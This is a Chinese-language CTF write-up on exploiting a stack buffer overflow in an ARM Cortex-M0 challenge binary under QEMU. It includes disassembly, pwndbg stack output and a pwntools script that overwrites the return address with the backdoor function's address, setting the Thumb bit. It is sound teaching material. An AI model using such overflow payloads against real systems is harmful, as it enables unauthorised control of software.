看题目也知道这个题给的应该是arm架构的程序了,那就免不了要了解arm的汇编和寄存器知识
[[arm-thumb指令集]]

# 初步处理
题目给了我们两个文件,一个是bash脚本:使用**qemu**来模拟arm架构,然后提供tcp通信串口用于接受输入与输出
```bash
#!/bin/bash
qemu-system-arm \
  -M microbit \
  -cpu cortex-m0 \
  -nographic \
  -serial tcp:127.0.0.1:2333,server \
  -kernel main \
```
注意这里 : ` -cpu cortex-m0 \`意思是使用的是Cortex-M模式,后面会有用()
>**quem**是一个用于模拟其他的计算机架构或者其他的操作系统的工具,他使用TCG(Tiny Code Generator),将目标指令动态翻译成宿主的指令

另一个文件是可执行文件,使用`file`和`checksec`来看看: 32bit lsb arm 没有开任何保护

# ida分析
 两个关键函数:main和secret后门函数
 只需要跳转secret就能直接输出flag了,那当然来研究一下arm里面栈的布局
 main:
 ```c
 int __fastcall main(int argc, const char **argv, const char **envp)
{
  char buf[12]; // [sp+4h] [bp+4h] BYREF

  uart_init();
  uart_puts(str: "Welcome to the ARM world\n");
  uart_puts(str: aSaySomething);
  uart_gets(buf, maxlen: 0x233u);
  return 0;
}
 ```
 非常简单的main,12B的buf,让后gets了233uh大小,溢出了
 按照x86的思路的话,直接溢出到返回值就好了,但是这里是arm,有什么区别呢
## 返回地址
arm的返回跳转函数是放在寄存器里面的,只有在非叶子函数(也就是调用了其他函数的时候),才会先把寄存器里面的值放到栈里面,但是这里调用了gets,所以返回值就在栈里面了,可以覆盖.
但是稍微注意一下,因为是32bit的程序,所以函数地址是4B长度

## 建立栈帧
 那栈上面会不会像x86一样存saved rbp呢? 对arm来说,存在栈指针寄存器SP用于存放栈顶指针,相当于rsp.    r7或r11是通用寄存器,但通常用于存放栈底指针,相当于rbp
 那会不会保存r7建立栈帧呢,答案是大部分会,具体需要看看汇编中的函数序言,那我们来看看main函数的汇编
 ```
 asmpwndbg> x /10i main
   0x240 <main>:        push    {r7, lr}
   0x242 <main+2>:      sub     sp, #16
   0x244 <main+4>:      add     r7, sp, #0
=> 0x246 <main+6>:      bl      0x104 <uart_init>
 ```
 可以看到,这里将r7和lr寄存器压栈了,分别储存的是栈底指针和上一个函数的返回地址,
 所以综合来看,栈的结构大概如下
 
| 栈底        |     |
| --------- | --- |
| pushed LR |     |
| pushed R7 |     |
| buf\[12]  |     |
比前面的题都要简单呢
直接写payload吧
```python
from pwn import *

#context.arch='arm'
p = remote("127.0.0.1",2333)
#pause()
backdoor = 0x27c 
offset   = 16          

payload = b'a' * offset + p32(backdoor)


p.sendline(payload)     
p.interactive()
```
运行一下,但是并没有成功xwx
把代码中的注释去掉,用pwndbg看看出了什么问题

# gdb查看
```gdb
─────────────────────────[ DISASM / armcm / thumb mode / set emulate on ]──────────────────────────
   0x25a <main+26>    ldr    r2, [pc, #0x1c]     R2, [main+56]
   0x25c <main+28>    adds   r3, r7, #4          R3 => 0x20003fe4 (0x20003fe0 + 0x4)
   0x25e <main+30>    movs   r1, r2
   0x260 <main+32>    movs   r0, r3
   0x262 <main+34>    bl     uart_gets                   <uart_gets>

 ► 0x266 <main+38>    movs   r3, #0                   R3 => 0
   0x268 <main+40>    movs   r0, r3
   0x26a <main+42>    mov    sp, r7                   R13 => 0x20003fe0
   0x26c <main+44>    add    sp, #__isr_vector+16     R13 => 0x20003ff0 (0x20003fe0 + 0x10)
   0x26e <main+46>    pop    {r7, pc}

   0x270 <main+48>    lsls   r0, r1, #3
─────────────────────────────────────────────[ STACK ]─────────────────────────────────────────────
00:0000│ r7 sp 0x20003fe0 —▸ 0 (__isr_vector) ◂— ands r0, r0 /* 0x20004000 */
01:0004│       0x20003fe4 ◂— 0x61616161 ('aaaa')
... ↓          3 skipped
05:0014│       0x20003ff4 —▸ 0x27c (secret) ◂— 0xaf00b580
06:0018│ r3    0x20003ff8 —▸ 0 (__isr_vector) ◂— ands r0, r0 /* 0x20004000 */
07:001c│       0x20003ffc —▸ 0x13fb (Reset_Handler+83) ◂— 0x52400
───────────────────────────────────────────[ BACKTRACE ]───────────────────────────────────────────
 ► 0 0x266 main+38
   1 0x27c secret
───────────────────────────────────────────────────────────────────────────────────────────────────
```
可以看到,现在程序停在了gets函数后面,栈里面已经有我们写入的payload了
从`0x20003fe4`到`0x20003ff0`覆盖了16B,然后是我们放进去的secret后门,这一点在下面的 BACKTRACE里面也能看出来,这里gdb识别为main来自secret,所以会在结束后跳过去

我们的溢出没有问题,那为什么会运行失败呢?

# arm中的thumb位
在arm中有两种汇编指令:arm和thumb
- arm指令每条4B
- thumb指令每条2B
这里arm和tgumb分别要求4B对齐和2B对齐,也就是指令地址必须是4的倍数或者2的倍数. 在二进制中,对应的就是后两位/后1位是0
>对齐的用处: cpu在读取数据时,如果不对齐,可能出现要进行两次访问.所以对齐可以提高内存访问效率

我们发现这里的最后的1个bit一定为零,不存储任何信息 --- arm将它利用了起来,作为标志位--**thumb位**:
1---thumb模式     0---arm模式
在要跳转到指令或者是函数时,就需要在后面加上标志位,但是函数和指令的真实地址是不用的

这里是什么模式呢?  在运行中不断查看LR寄存器,发现里面的值全部都是奇数,所以是thumb模式了,其实这里从启动脚本的`-cpu cortex-m0 \`也能看出来,在网上轻松查到这个cpu的全部指令都是thumb
*注意:这里要区分函数的入口地址和跳转地址*
- 使用p或者x命令看到是函数的入口地址: 记录的是函数存放的位置,由于内存对齐,所以是偶数
- 只有要跳转时才需要告诉cpu我要执行怎么指令,加上thumb位

****
所以我们只需要在secret函数的最后一位加一就可以了
也可以用位运算的形式: `|1`按位或,将最后一位强行置1

解决!armed elf is eazy  (- w -)




